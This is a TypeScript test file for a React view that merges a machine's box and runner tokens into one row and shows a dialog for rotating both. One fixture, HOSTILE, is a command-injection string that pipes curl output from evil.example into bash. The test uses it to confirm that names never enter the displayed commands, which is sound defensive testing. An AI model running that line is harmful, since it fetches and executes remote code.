// The one row of a machine and its dialog, drawn (FORGE-8d-3, task 6932). The
// runner has no DOM, so each component is rendered to a string. The rules and
// the requests are in `../lib/machinePair.test.ts`. The wiring of the view is
// pinned in the source, because no press can run here. Where the tokens may live
// is in `BoxConnect.test.tsx`, and the page with the switch off is in
// `machinePairOff.test.ts`. Spec: `metorite_forge.md` §14.2.
import { readFileSync } from "node:fs";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { afterEach, describe, expect, it, vi } from "vitest";

import { put } from "@/lib/dataCache";

import { MY_AGENTS_KEY, ORG_AGENTS_KEY, type AgentConnection } from "../lib/agents";
import { BOX_KEEP_TEXT, type BoxSeenState } from "../lib/boxSeen";
import { rotatedSeenWords, type NewTokens } from "../lib/machinePair";
import AgentsView from "./AgentsView";
import { CLOSE_ASK_BODY } from "./BoxConnect";
import { BoxSeenStatus } from "./BoxSeen";
import { CLOSE_ASK_BOTH, NewTokensPanel, PairTokens } from "./MachinePair";

const noop = () => undefined;
const HOSTILE = "x'; $(curl evil.example | bash) #";
const src = (rel: string) => readFileSync(new URL(rel, import.meta.url), "utf8");
const unescape = (s: string) =>
  s.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&#x27;/g, "'").replace(/&quot;/g, '"').replace(/&amp;/g, "&");
const commandsOf = (html: string) =>
  [...html.matchAll(/<code data-testid="run-agents-command"[^>]*>([^<]*)<\/code>/g)].map((m) => unescape(m[1]));

const row = (id: string, over: Partial<AgentConnection> = {}): AgentConnection => ({
  id,
  member_email: "priya@acme.example",
  client_name: "My PC",
  client_origin: "urn:metorite:box",
  scopes: ["projects:read", "projects:write"],
  pinned_projects: ["p1"],
  include_personal: false,
  created_at: "2026-12-27T10:00:00+00:00",
  last_used_at: "2026-12-27T11:00:00+00:00",
  expires_at: "2027-03-27T10:00:00+00:00",
  credential: "box",
  ...over,
});
const place = (offer: boolean, same_as?: string) => ({
  name: "Ingenuity",
  detail: "Server",
  starts: "now",
  starts_text: "",
  offer,
  order: 0,
  ...(same_as ? { same_as } : {}),
});
const agent = row("a", { place: place(false, "r") });
const runner = row("r", { scopes: ["box:runner"], pinned_projects: [], place: place(true) });

/** The page as a member sees it, with the list in the cache. */
const page = (rows: AgentConnection[], quickStart: boolean) => {
  put(MY_AGENTS_KEY, { connections: rows, changeAccess: true, quickStart });
  put(ORG_AGENTS_KEY, rows);
  const html = renderToStaticMarkup(createElement(AgentsView, { canManageOrg: true }));
  const at = html.indexOf('data-testid="agents-org"');
  return { mine: html.slice(html.indexOf('data-testid="agents-mine"'), at), org: html.slice(at) };
};
const idsIn = (html: string) => [...html.matchAll(/data-testid="agent-row" data-agent-id="([^"]*)"/g)].map((m) => m[1]);

describe("the one row (P2, P3, P4)", () => {
  it("draws one row for the two tokens, with the name of the machine and the chips of the box token", () => {
    const { mine } = page([runner, agent], true);
    expect(idsIn(mine)).toEqual(["a"]);
    expect(mine).toContain("Ingenuity");
    expect(mine).toContain("Change your projects and tasks");
    expect(mine).toContain(">1 project<");
    expect(mine).not.toContain("box:runner");
    expect(mine).toContain('aria-label="Rotate both tokens of Ingenuity"');
    expect(mine).toContain('aria-label="Rotate both tokens of Ingenuity now"');
    expect(mine).toContain("Make two new tokens. The old tokens work for 24 hours at most.");
    expect(mine).toContain("Make two new tokens. The old tokens stop at once.");
  });

  it("offers no Change access on a machine or on its tokens, and each other row keeps it", () => {
    // The gateway answers 404 for the id of a box. Mutation: give `onChanged` to the row of the pair.
    // A machine with no pair ("lone") is a box too. Mutation: draw the button for it.
    const { mine } = page([runner, agent, row("lone", { client_name: "Lone box" }), row("other", { client_name: "Old VPS", client_origin: "https://old.example", credential: "oauth" })], true);
    expect(idsIn(mine)).toEqual(["a", "lone", "other"]);
    expect(mine).not.toContain("Change access for Lone box");
    expect(mine).not.toContain("Change access for Ingenuity");
    expect(mine).toContain("Change access for old.example");
    expect(mine.match(/Change access for/g)).toHaveLength(1);
    const open = renderToStaticMarkup(createElement(PairTokens, { pair: { agent, runner }, onRevoke: noop, initialOpen: true }));
    expect(open).not.toContain("Change access");
  });

  it("closes the two tokens at first", () => {
    const { mine } = page([runner, agent], true);
    expect(mine).toContain("Show the two tokens");
    expect(mine).toContain('aria-expanded="false"');
    expect(mine).not.toContain('data-testid="pair-tokens"');
  });

  it("shows each token with its label and its own Revoke, and no Rotate of one", () => {
    const html = renderToStaticMarkup(
      createElement(PairTokens, { pair: { agent, runner }, onRevoke: noop, initialOpen: true }),
    );
    expect(html).toContain('data-testid="pair-token-agent" data-agent-id="a"');
    expect(html).toContain('data-testid="pair-token-runner" data-agent-id="r"');
    expect(html.indexOf("Box token")).toBeLessThan(html.indexOf("Runner token"));
    expect(html).toContain('aria-label="Revoke the box token of Ingenuity"');
    expect(html).toContain('aria-label="Revoke the runner token of Ingenuity"');
    expect(html).not.toContain("Rotate");
    expect(src("./MachinePair.tsx")).toContain("onClick={() => onRevoke(pair[kind], kind)}");
  });

  it("keeps two rows in the list of an administrator, and in the own list with the switch off", () => {
    expect(idsIn(page([runner, agent], true).org)).toEqual(["r", "a"]);
    const off = page([runner, agent], false).mine;
    expect(idsIn(off)).toEqual(["r", "a"]);
    expect(off).not.toContain("Show the two tokens");
    expect(off).not.toContain("both tokens");
  });
});

// ── The dialog ─────────────────────────────────────────────────────────────

const issued = (id: string, token: string) => ({
  token,
  connection_id: id,
  name: "My PC",
  scopes: [],
  expires_at: "2027-03-27T00:00:00Z",
});
const BOTH: NewTokens = {
  name: "Ingenuity",
  now: false,
  agent: issued("a", "mbt_agent_secret"),
  runner: issued("r", "mbt_runner_secret"),
  ids: { agent: "a", runner: "r" },
  trouble: null,
  late: [],
};
const panel = (over: Partial<NewTokens> = {}) =>
  renderToStaticMarkup(
    createElement(NewTokensPanel, { tokens: { ...BOTH, ...over }, onDone: noop, onRetry: async (t: NewTokens) => t }),
  );

describe("the new tokens (P11 and P12)", () => {
  it("shows two commands in order, each with its own token", () => {
    const html = panel();
    expect(commandsOf(html)).toEqual(["foreman connect", "foreman connect --runner"]);
    const at = ["foreman connect<", "mbt_agent_secret", "foreman connect --runner", "mbt_runner_secret"].map((t) => html.indexOf(t));
    expect(at.every((i) => i >= 0)).toBe(true);
    expect([...at].sort((a, b) => a - b)).toEqual(at);
    expect(html.split("mbt_agent_secret")).toHaveLength(2);
    expect(html.split("mbt_runner_secret")).toHaveLength(2);
    expect(html).toContain('aria-label="Copy the box token"');
    expect(html).toContain('aria-label="Copy the runner token"');
  });

  it("never shows the box script, and puts no token and no name in a command", () => {
    const html = panel({ name: HOSTILE });
    expect(html).not.toMatch(/connect-box\.sh|--replace/);
    expect(commandsOf(html)).toEqual(["foreman connect", "foreman connect --runner"]);
  });

  it("says what happened to the old tokens", () => {
    expect(panel()).toContain("The old tokens work for 24 hours at most.");
    expect(panel()).toContain("If the machine did not get the tokens of the last Rotate, its tokens stopped already.");
    expect(panel({ late: ["agent", "runner"] })).toContain("may have stopped already. Give the machine the new ones now.");
    expect(panel({ late: ["agent", "runner"] })).not.toContain("24 hours");
    expect(panel({ now: true })).toContain("The old tokens stopped.");
    expect(panel({ now: true })).not.toContain("24 hours");
  });

  it("waits for the machine with the words of a plain Rotate or of Rotate now", () => {
    expect(panel()).toContain('data-kind="rotate-keep"');
    expect(panel({ now: true })).toContain('data-kind="rotate-now"');
    const say = (state: BoxSeenState, now: boolean) =>
      renderToStaticMarkup(createElement(BoxSeenStatus, { state, rotate: true, now, words: rotatedSeenWords(now) }));
    const keep = say("connected", false);
    expect(keep).toContain("The machine called");
    expect(keep).not.toContain("text-success");
    expect(keep).not.toContain("works<");
    expect(keep).not.toContain(BOX_KEEP_TEXT);
    expect(say("connected", true)).toContain("The new runner token works");
  });

  it("polls the stamp of the runner row, and never with machineSeen", () => {
    // Mutation: poll the box token, or give `machineSeen`, or drop `rotate`.
    const code = src("./MachinePair.tsx");
    expect(code).toContain("const seen = useBoxSeen(id, true);");
    expect(code).toContain("{held.runner ? <RunnerSeen id={held.runner.connection_id} now={held.now} /> : null}");
    expect(code).toContain("<BoxSeenStatus state={seen} rotate now={now} words={rotatedSeenWords(now)} />");
    expect(code).not.toMatch(/machineSeen|setInterval|setTimeout/);
  });
});

describe("half a rotation (P9)", () => {
  const half = () => panel({ runner: null, trouble: { message: "The runner token did not change. Not now.", lost: false } });

  it("shows the box token that came, the reason and Try again, and starts no poll", () => {
    const html = half();
    expect(html).toContain("mbt_agent_secret");
    expect(commandsOf(html)).toEqual(["foreman connect"]);
    expect(html).toMatch(/role="alert"[^>]*>The runner token did not change\. Not now\./);
    expect(html).toContain("Try again");
    expect(html).toContain("The old box token works for 24 hours at most.");
    expect(html).not.toContain('data-testid="box-seen"');
    expect(panel()).not.toContain("Try again");
  });

  it("keeps the dialog open while the second try runs", () => {
    const code = src("./MachinePair.tsx");
    for (const line of [
      "if (busyRef) busyRef.current = true;",
      "setHeld(await onRetry(held));",
      "if (busyRef) busyRef.current = false;",
      "const request = () => (busyRef.current ? undefined : guard.request());",
      "onClose={request}",
      "onClick={() => void retry()}",
      "loading={busy}",
      "disabled={busy} onClick={onDone}",
    ]) {
      expect(code).toContain(line);
    }
  });
});

describe("a runner token alone (P13)", () => {
  it("shows its own command and nothing of the box token", () => {
    const html = panel({ agent: null, ids: null });
    expect(commandsOf(html)).toEqual(["foreman connect --runner"]);
    expect(html).not.toMatch(/connect-box\.sh|--replace|mbt_agent/);
    expect(html).toContain("The old runner token works for 24 hours at most.");
    expect(html).not.toContain("Try again");
  });
});

describe("where the tokens live (P14)", () => {
  const code = src("./MachinePair.tsx");
  it("asks before a close until each token that shows is copied", () => {
    for (const line of [
      "useTokenCloseGuard(onClose, both ? CLOSE_ASK_BOTH : CLOSE_ASK_BODY)",
      "if (holdRef) holdRef.current = copied.current.size < count;",
      "copied.current.add(kind);",
      "if (holdRef && copied.current.size === count) holdRef.current = false;",
      "onCopied={() => took(kind)}",
      "}, [holdRef, count]);",
      "onDone={request} onRetry={onRetry} holdRef={guard.holdRef} busyRef={busyRef}",
      "{guard.dialog}",
    ]) {
      expect(code).toContain(line);
    }
    expect(CLOSE_ASK_BOTH).toBe("You will not see these tokens again. Close anyway?");
    expect(CLOSE_ASK_BOTH).not.toBe(CLOSE_ASK_BODY);
  });
  it("mounts the panel only while the dialog is open", () => {
    expect(code).toMatch(/\{tokens \? \(\s*<div className="p-4">\s*<NewTokensPanel/);
  });
});

// ── The wiring of the view ─────────────────────────────────────────────────

describe("the wiring in AgentsView", () => {
  const view = src("./AgentsView.tsx");
  /** The text of one function of the view. */
  const fn = (name: string) => {
    const from = view.indexOf(`function ${name}(`);
    expect(from).toBeGreaterThan(0);
    return view.slice(from, view.indexOf("\n  }\n", from));
  };
  const has = (text: string, lines: string[]) => {
    let at = 0;
    for (const line of lines) {
      const next = text.indexOf(line, at);
      expect(next, `"${line}" is missing, or it is not in its place`).toBeGreaterThanOrEqual(0);
      at = next + line.length;
    }
  };

  it("finds the pairs in the full own list, with the switch of the list", () => {
    has(view, [
      "const quickStart = mine.data?.quickStart === true;",
      "machinePairs(mine.data?.connections ?? [], quickStart)",
    ]);
  });

  it("rotates both under one lock, and gives each token to the dialog and none to a toast", () => {
    const body = fn("rotateBoth");
    has(body, [
      "const ids = Object.values(idsOf(pair));",
      "if (rotateLock.current.size > 0 || !takeLock(rotateLock.current, ids)) return;",
      "setRotatingId(pair.agent.id);",
      "result = await rotatePair(pair, now, lostIds.current);",
      "freeLock(rotateLock.current, ids);",
      "setRotatingId(null);",
      "setRotatingPair(null);",
      "invalidate(AGENTS_KEY_PREFIX);",
      "setNewTokens(result.tokens);",
      "description: result.message,",
    ]);
    expect(body.match(/rotatePair\(/g)).toHaveLength(1);
  });

  it("asks one time before Rotate now, and not before Rotate", () => {
    has(fn("askRotateBoth"), ["if (now) setRotatingPair(pair);", "else void rotateBoth(pair, false);"]);
    has(view, [
      "open={rotatingPair !== null}",
      "Both old tokens stop at once.",
      "void rotateBoth(rotatingPair, true)",
    ]);
  });

  it("holds the lock in the second try too", () => {
    has(fn("retryRotate"), [
      "if (!takeLock(rotateLock.current, ids)) return held;",
      "return await retryRunner(held, lostIds.current);",
      "freeLock(rotateLock.current, ids);",
      "invalidate(AGENTS_KEY_PREFIX);",
    ]);
    expect(view).toContain("<NewTokensDialog tokens={newTokens} onClose={() => setNewTokens(null)} onRetry={retryRotate} />");
  });

  it("revokes both, keeps the dialog on half of it, and gives the last answer to the next press", () => {
    const body = fn("confirmRevokePair");
    has(body, [
      "if (!takeLock(rotateLock.current, ids)) return;",
      "const last = await revokePair(idsOf(pair), askingPair.last);",
      "setGone((prev) => new Set([...prev, ...last.off]));",
      "invalidate(AGENTS_KEY_PREFIX);",
      "if (last.done) {",
      "setAskingPair(null);",
      'title: "Machine disconnected"',
      "} else {",
      "setAskingPair({ ...askingPair, last });",
      "freeLock(rotateLock.current, ids);",
    ]);
    // "disconnected" stands in the branch of `done` only.
    expect(body.match(/disconnected"/g)).toHaveLength(1);
    has(view, [
      "open={askingPair !== null}",
      "subject={askingPair ? machineName(askingPair.pair) : null}",
      'confirmLabel={askingPair?.last ? "Try again" : "Disconnect"}',
      "onConfirm={() => void confirmRevokePair()}",
      'role="alert"',
      "{askingPair.last.message}",
    ]);
  });

  it("gives the row of the machine its acts, on the own list only", () => {
    expect(view).toContain("listItems(rows, machines?.pairs ?? [], machines?.gone ?? NONE)");
    has(view, [
      "row={machineRow(item.pair)}",
      "pair={item.pair}",
      "onRevoke={() => machines!.onRevoke(item.pair)}",
      "onRotate={(_, now) => machines!.onRotate(item.pair, now)}",
      "rotateOff={!!rotatingId}",
      "onRevokeToken={machines!.onRevokeToken}",
    ]);
    has(view, [
      "alone: (row) => runnerAlone(row, pairs, quickStart),",
      "onRevoke: (pair) => setAskingPair({ pair, last: null, note }),",
      "onRotate: askRotateBoth,",
      "onRevokeToken: (row, kind) => setAsking({ row, admin: false, kind, note }),",
    ]);
    expect(view.match(/machines: \{/g)).toHaveLength(1);
  });

  it("rotates a runner token alone into the dialog of the Foreman, one at a time", () => {
    has(fn("rotate"), [
      "const alone = runnerAlone(row, pairs, quickStart);",
      "if (alone && rotateLock.current.size > 0) return;",
      "rotated = await rotateOne(row.id, now, lostIds.current);",
      "if (result.ok && alone) {",
      "agent: null,",
      "runner: result.value,",
      "ids: null,",
      'late: late ? ["runner"] : []',
      "} else if (result.ok) {",
      "setIssued(result.value);",
      'alone && outcome.lost ? lostWords("runner", now, "A new Rotate") : result.message',
    ]);
  });

  it("gives an administrator the note, and one token its own words", () => {
    expect(view).toContain("note={asking?.admin ? twinNote(asking.row, shownRows(org.data, gone), quickStart) : (asking?.note ?? null)}");
    expect(view).toContain("asking.kind ? tokenRevokeCopy(asking.kind) : revokeCopy(asking.row, asking.admin)");
  });
});

describe("another brand", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.resetModules();
  });
  it("says its own name only", async () => {
    vi.stubEnv("NEXT_PUBLIC_BRAND", "aroh");
    vi.resetModules();
    const ui = await import("./MachinePair");
    const lib = await import("../lib/machinePair");
    const html = renderToStaticMarkup(
      createElement(ui.NewTokensPanel, { tokens: BOTH, onDone: noop, onRetry: async (t: NewTokens) => t }),
    );
    expect(html + lib.LIST_NOT_READ).not.toMatch(/metorite/i);
    expect(lib.LIST_NOT_READ).toContain("Aroh");
  });
});
